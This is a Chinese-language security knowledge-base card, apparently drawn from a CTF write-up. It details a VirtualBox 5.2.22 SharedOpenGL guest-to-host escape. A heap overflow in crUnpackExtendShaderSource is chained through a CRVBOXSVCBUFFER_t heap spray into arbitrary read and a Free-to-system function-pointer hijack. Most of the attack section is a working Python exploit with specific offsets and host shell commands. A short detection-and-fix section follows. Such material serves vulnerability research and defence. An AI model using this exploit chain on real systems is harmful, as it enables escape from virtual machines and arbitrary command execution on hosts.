---
id: binary-pwn-sandbox-escape-virtualbox-sharedopengl-shadersource-heap-overflow-crconnection-system
title: VirtualBox SharedOpenGL 3D 加速 crUnpackExtendShaderSource 漏检末个 pLocalLength：\0→\n 堆溢出改 CRVBOXSVCBUFFER_t，经 CRConnection 任意读并把 Free 指针换成 system 逃逸
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: virtualbox-sharedopengl-shadersource-plocallength-heap-overflow-crconnection-system
tags:
- virtualbox
- hypervisor
- vm-escape
- sandbox-escape
- opengl
- sharedopengl
- hgcm
- heap-overflow
- validation-bypass
- newline-overflow
- heap-spray
- arbitrary-read
- function-pointer-hijack
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1328
  verified_at: '2026-12-16T17:34:02+08:00'
  notes: 已对照原文核对（content.md 全文 + 1 张图，图为纯黑无法辨认，不影响正文）：crUnpackExtendShaderSource 末个 pLocalLength 未校验、0x00→0x0a 受限溢出、CRVBOXSVCBUFFER_t 双溢出篡改、CRConnection 任意读与 Free→system 偏移（0x20650/0x22e070/0x18ef50/0x4f440 等）均与原文及代码摘录一致；原文仅给挑战目标 VirtualBox 5.2.22（环境版本），无明确受影响区间，已 --clear 未设 affected_versions；无自有 CVE（CVE-2018-3055/CVE-2019-2446 仅文中提及）。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-virtualbox-sharedopengl-shadersource-heap-overflow-crconnection-system/
draft: false
kb_aliases:
- VirtualBox 虚拟机逃逸
- SharedOpenGL 逃逸
- glShaderSource 堆溢出
- crUnpackExtendShaderSource
- CRVBOXSVCBUFFER_t 篡改
- CRConnection 劫持
- pLocalLength 堆溢出
- 0x00 转 0x0a 堆溢出
---

## 一句话结论

VirtualBox 5.2.22 的 3D 加速（SharedOpenGL/HGCM）在 `crUnpackExtendShaderSource` 解析 `glShaderSource()` 扩展消息时，`pos_check` 的越界校验只在下一轮循环才做，最后一个 `pLocalLength[i]` 从未被检查——把它设得足够大，后面把 `\0` 改成 `\n` 的循环就会越界把堆上的 0 字节批量改写成 0x0a（受限堆溢出）。guest 先堆喷 `CRVBOXSVCBUFFER_t` 对象，用这次溢出面改坏相邻对象的 uiId/uiSize 造出第二次可控溢出，把相邻的 CRVBOXSVCBUFFER_t 伪造成指向 `CRConnection` 的假对象，于是可任意改写 `CRConnection`：改 pHostBuffer/HostBufSz 拿任意读，再把 `Free()` 函数指针换成 `system()` 并在对象偏移 0 放命令串，触发 `Free()` 即在宿主进程执行任意命令，完成虚拟机逃逸。

## 原理

- **攻击面**：VirtualBox 3D 加速（Guest Additions OpenGL pass-through）经 HGCM 把 guest 的 GL 命令序列化成 Chromium 命令消息发给宿主 SharedOpenGL 服务；`glShaderSource()` 对应 `crUnpackExtendShaderSource()`（`src/VBox/HostServices/SharedOpenGL/unpacker/unpack_shaders.c`）。宿主用 `READ_DATA`/`DATA_POINTER` 宏从堆上的 HGCM 消息缓冲区取字段。
- **漏洞代码要点**：依次读 `shader`、`count`、`hasNonLocalLen`、`pLocalLength` 指针（DATA_POINTER(20)）。`count >= UINT32_MAX/sizeof(char*)/4` 时拒绝——但只防了无符号过大；想用 `count=0x80000000` 让 `count*sizeof(char*)` 溢出为 0 的思路被有符号循环挡住（i 为有符号整数，count 为负则不进入循环）。`hasNonLocalLen>0` 时还要再跳 count 个 `length`。
  - 校验循环：`if (pLocalLength[i] <= 0 || pos_check >= INT32_MAX - pLocalLength[i] || !DATA_POINTER_CHECK(pos_check)) error; pos_check += pLocalLength[i];` —— **`DATA_POINTER_CHECK(pos_check)` 检查的是“加上当前长度之前”的 pos_check**，循环到最后一个元素时不再有下一轮校验，因此 `pLocalLength[count-1]` 可任意大。
  - 随后的双重循环：`ppStrings[i] = DATA_POINTER(pos, char)`，`jUpTo = (i == count-1) ? pLocalLength[i]-1 : pLocalLength[i]`；`for (j=0; j<jUpTo; ++j) if (pString[j]=='\0') pString[j]='\n';`。当 `count=1` 时首元素也是最后一个元素，`pLocalLength[0]` 不受校验 → 遍历越过消息缓冲边界，把堆上后续的 0x00 字节逐批改成 0x0a（**只能 0x00→0x0a 的受限堆溢出**）。若 `hasNonLocalLen<=0`（无 length 数组），还先 `pLocalLength[i] -= 1`（jUpTo 再多减 1）。
  - 之后 `cr_unpackDispatch.ShaderSource(shader, 1, ppStrings, 0)` 并 crFree(ppStrings)。
- **对象布局**：`CRVBOXSVCBUFFER_t { uint32_t uiId; uint32_t uiSize; void* pData; pNext; pPrev; }`（唯一 ID、可控大小、guest 可写的数据指针 + 双向链表）；`CRConnection` 含 alloc()/Free() 等函数指针和指向 guest 可读缓冲区的指针。破坏前者可得任意写，破坏后者可得任意读与任意代码执行。
- **堆喷**：`alloc_buf()` 分配 CRVBOXSVCBUFFER_t（原文 spray_len=0x30、spray_num=0x2000，经验上这些缓冲会连续且 pData 与下一个 CRVBOXSVCBUFFER_t 相邻）；再发 `SHCRGL_GUEST_FN_WRITE_READ_BUFFERED`（`hole_pos = spray_num - 0x10`，写 `"A"*0x1000`）造洞，让随后同尺寸消息块复用该位置、紧邻 CRVBOXSVCBUFFER_t。
- **第一次溢出（0x00→0x0a）**：发一个与洞内释放块同尺寸（0x30）的 ShaderSource 扩展消息：`count=1`、`hasNonLocalLen=0`、`pLocalLength[0]=0x22`。0x22 的来历：消息 0x30 字节、pString 偏移 0x28（到消息尾 8 字节）、glibc 64 位块头 0x10、uiId+uiSize 8 字节，再加 pLocalLength[0] 被减 1 偏移 2 字节 ⇒ 8+0x10+8+2=0x22。溢出只改写相邻 CRVBOXSVCBUFFER_t 的 uiId/uiSize（不碰 pData）：uiSize 从 0x30 变成 0x0a0a0a30（三个 0 字节变 0x0a），uiId 也变成含 0x0a 的新值。
- **定位被破坏对象**：遍历 spray 的 ID 对每个对象发 `SHCRGL_GUEST_FN_WRITE_BUFFER`，除 hole_pos 外被破坏的对象因 ID 不符而返回错误（IOError）→ 找到旧 ID；把旧 ID 的十六进制串里 `00` 换成 `0a` 得 new_id。
- **第二次溢出（可控）**：用 new_id 和巨大 size 0x0a0a0a30 发 `SHCRGL_GUEST_FN_WRITE_BUFFER`，数据长度 spray_len+0x10（跳过块头），内容 `pack("<IIQQQ", 0x13371337, 0x290, pConn, 0, 0)` —— 把第二个 CRVBOXSVCBUFFER_t（或相邻对象）改成 uiId=0x13371337、uiSize=0x290、pData=CRConnection 的假对象。此后以 ID 0x13371337 对该假对象发 WRITE_BUFFER 就能任意改写 CRConnection 的字段。
- **任意读**：`SHCRGL_GUEST_FN_READ` 会把 pHostBuffer 指向的数据发回 guest。用假对象把 `OFFSET_CONN_HOSTBUF` 写成目标地址、`OFFSET_CONN_HOSTBUFSZ` 写成 n，再用 self.client2（泄露的 CRConnection 的 client id）发 `SHCRGL_GUEST_FN_READ` 即读出任意宿主内存。
- **任意代码执行**：CRConnection 里的 `alloc()`、`Free()` 等函数指针调用时以 CRConnection 自身为第一个参数。覆写 `OFFSET_CONN_FREE` 为 system，并把偏移 0 处写成命令串；再用 self.client2 向宿主发任意有效消息即可触发 `Free()` → `system(cmd)`。
- **找 system()**：从 `CRConnection + OFFSET_CONN_FREE` 读出 `crVBoxHGCMFree`（在 VBoxOGLhostcrutil 模块内，该模块也含 libc 的其它 stub）；`VBoxOGLhostcrutil = crVBoxHGCMFree - 0x20650`；`memset = read64(VBoxOGLhostcrutil + 0x22e070)`；`libc = memset - 0x18ef50`；`system = libc + 0x4f440`（原文 5.2.22 64-bit 环境偏移）。
- **信息泄露来源（CVE-2019-2446）**：5.2.22 已修 CVE-2018-3055 的越界读，但 `svcGetBuffer()` 分配来存放 guest 消息的堆缓冲不清零，返回给 guest 的消息数据带出未初始化堆残留，可泄 CRConnection 等宿主堆对象（原文 `msg = make_oob_read(OFFSET_CONN_CLIENT); leak = crmsg(client, msg, 0x290)[16:24]`）；该未初始化内存问题后来被修复并分配 CVE-2019-2446。
- **命令长度限制**：用 system 直接写超过 16 字节字符串会覆盖偏移 0x10 处的指针导致段错误，原文改用短命令三段走：`mv Desktop a`、`mv a/flag.txt b`、`mousepad b`。

## 触发条件

- VirtualBox 5.2.22（或存在该 `crUnpackExtendShaderSource` 校验缺陷的版本），宿主 Linux（原文 64 位 xubuntu）；guest 开启 3D 加速使 SharedOpenGL/HGCM 通道可用。
- 攻击者能在 guest 内执行代码（构造 CR/HGCM 消息，原文用 3dpwn 类库）。
- 需要一次堆信息泄露（原文靠 svcGetBuffer 未清零的未初始化内存泄露 CRConnection 指针），或可替代的堆布局/指针泄露。
- 能在 guest 侧大量 alloc_buf 分配 CRVBOXSVCBUFFER_t 并触发 glShaderSource 扩展消息。

## 利用步骤

1. 泄露 CRConnection 指针：借 svcGetBuffer 未清零的消息缓冲未初始化内存数据（`crmsg(client, msg, 0x290)[16:24]`）。
2. 堆喷 CRVBOXSVCBUFFER_t：`alloc_buf` spray_num=0x2000、spray_len=0x30；发 `SHCRGL_GUEST_FN_WRITE_READ_BUFFERED`（hole_pos=spray_num-0x10，写 0x1000 字节）造洞。
3. 第一次溢出：发 0x30 字节 ShaderSource 扩展消息，count=1、hasNonLocalLen=0、pLocalLength[0]=0x22 → 0x00→0x0a 覆盖相邻对象 uiId/uiSize。
4. 遍历 ID 发 `SHCRGL_GUEST_FN_WRITE_BUFFER` 找出报错对象 → 旧 ID → hex 内 `00` 换 `0a` 得 new_id。
5. 第二次溢出：用 new_id 与 size 0x0a0a0a30 写 `pack("<IIQQQ", 0x13371337, 0x290, pConn, 0, 0)`（长度 spray_len+0x10）把假对象 pData 指向 CRConnection。
6. 任意读：以 0x13371337 改 OFFSET_CONN_HOSTBUF=where、OFFSET_CONN_HOSTBUFSZ=n，client2 发 SHCRGL_GUEST_FN_READ 读回。
7. 算 system：读 OFFSET_CONN_FREE 得 crVBoxHGCMFree → VBoxOGLhostcrutil 基址 → memset → libc → system。
8. 覆写 OFFSET_CONN_FREE=system、偏移 0 写短命令串；client2 发任意有效消息触发 Free()，在宿主执行命令取 flag。

## PoC

原文 exp 核心片段（基于 3dpwn；偏移均为原文 5.2.22 / 64-bit 环境，省略导入与 hgcm 封装）：

```python
# 1) 未初始化内存泄露 CRConnection 指针
msg = make_oob_read(OFFSET_CONN_CLIENT)
leak = crmsg(client, msg, 0x290)[16:24]

# 2) 堆喷 CRVBOXSVCBUFFER_t + 留洞
bufs = []
for i in range(spray_num):                       # spray_num=0x2000
    bufs.append(alloc_buf(self.client, spray_len))   # spray_len=0x30
hole_pos = spray_num - 0x10
hgcm_call(self.client, SHCRGL_GUEST_FN_WRITE_READ_BUFFERED,
          [bufs[hole_pos], "A" * 0x1000, 1337])

# 3) 第一次溢出：count=1 -> pLocalLength[0] 就是“最后一个元素”，不受校验
msg = (pack("<III", CR_MESSAGE_OPCODES, 0x41414141, 1)
       + '\0\0\0' + chr(CR_EXTEND_OPCODE)
       + 'aaaa'
       + pack("<I", CR_SHADERSOURCE_EXTEND_OPCODE)
       + pack("<I", 0)       # shader
       + pack("<I", 1)       # count
       + pack("<I", 0)       # hasNonLocalLen
       + pack("<I", 0x22))   # pLocalLength[0]
crmsg(self.client, msg, spray_len)

# 4) 找到被破坏的对象并还原其新 ID
found = -1
for i in range(spray_num):
    if i != hole_pos:
        try:
            hgcm_call(self.client, SHCRGL_GUEST_FN_WRITE_BUFFER, [bufs[i], spray_len, 0, ""])
        except IOError:
            found = bufs[i]; break
new_id = int(("%08x" % found).replace("00", "0a"), 16)

# 5) 第二次溢出：假对象指向 CRConnection
fake = pack("<IIQQQ", 0x13371337, 0x290, self.pConn, 0, 0)
hgcm_call(self.client, SHCRGL_GUEST_FN_WRITE_BUFFER,
          [new_id, 0x0a0a0a30, spray_len + 0x10, fake])

# 6) 任意读
hgcm_call(self.client, SHCRGL_GUEST_FN_WRITE_BUFFER,
          [0x13371337, 0x290, OFFSET_CONN_HOSTBUF, pack("<Q", where)])
hgcm_call(self.client, SHCRGL_GUEST_FN_WRITE_BUFFER,
          [0x13371337, 0x290, OFFSET_CONN_HOSTBUFSZ, pack("<I", n)])
res, sz = hgcm_call(self.client2, SHCRGL_GUEST_FN_READ, ["A"*0x1000, 0x1000])

# 7) 计算 system 并接管 Free 指针
self.crVBoxHGCMFree = self.read64(self.pConn + OFFSET_CONN_FREE)
self.VBoxOGLhostcrutil = self.crVBoxHGCMFree - 0x20650
self.memset = self.read64(self.VBoxOGLhostcrutil + 0x22e070)
self.libc = self.memset - 0x18ef50
self.system = self.libc + 0x4f440
hgcm_call(self.client, SHCRGL_GUEST_FN_WRITE_BUFFER,
          [0x13371337, 0x290, OFFSET_CONN_FREE, pack("<Q", at)])
hgcm_call(self.client, SHCRGL_GUEST_FN_WRITE_BUFFER,
          [0x13371337, 0x290, 0, cmd])
# 再用 self.client2 向宿主发任意有效消息触发 Free()

# 原文用 16 字节以内的短命令分段改名（直接写长串会盖到偏移 0x10 的指针而段错误）
p.rip(p.system, "mv Desktop a\0")
p.rip(p.system, "mv a/flag.txt b\0")
p.rip(p.system, "mousepad b\0")
```

## 变体与关联

- 同系列 VirtualBox 逃逸卡：`binary-pwn-sandbox-escape-virtualbox-lsilogic-vboxscsi-hgcm-phgcmport-rop`（vboxscsi 越界读写 + HGCM 堆喷 + pHGCMPort 栈迁移 ROP）、`binary-pwn-sandbox-escape-virtualbox-nat-dhcp-request-bphlen-heap-overflow-uma-zone-funcptr-escape`、`binary-pwn-sandbox-escape-virtualbox-nat-dhcp-decline-dhcp-find-option-oob-read-arp-leak`、`binary-pwn-sandbox-escape-virtualbox-nat-tftp-backslash-dir-traversal`。
- 信息泄露：`svcGetBuffer()` 未清零消息缓冲的未初始化内存泄露（CVE-2019-2446）；旧版 3D 加速 OOB read CVE-2018-3055（5.2.20 已修）。
- 变体（原文结论）：也可不用 info leak，通过更精细的堆布局直接溢出到 CRConnection、改 cbHostBuffer 字段得到越界读原语。
- 边界：偏移/符号随 VirtualBox 版本与 libc 不同（原文为 5.2.22 64-bit 环境）；修复后 `pos_check` 完整校验最后一个元素即不可利用。

## 检测与防御

- 修复：`crUnpackExtendShaderSource` 逐个元素（含最后一个）完整校验 `pLocalLength` 并限制总长度在消息缓冲区内；`svcGetBuffer()` 返回前清零缓冲。
- 加固：升级 VirtualBox 至修复版本；生产环境禁用 3D 加速（关闭 SharedOpenGL/HGCM 3D 通道）；不可信 guest 与宿主隔离。
- 检测：guest 侧短时间大量 alloc_buf(0x30) 与 WRITE_READ_BUFFERED 大块写入、单次 ShaderSource 消息 count=1 且 pLocalLength 异常大、CRVBOXSVCBUFFER_t 的 ID 出现 0x0a 混入、宿主 VBoxOGL* 进程异常崩溃等。
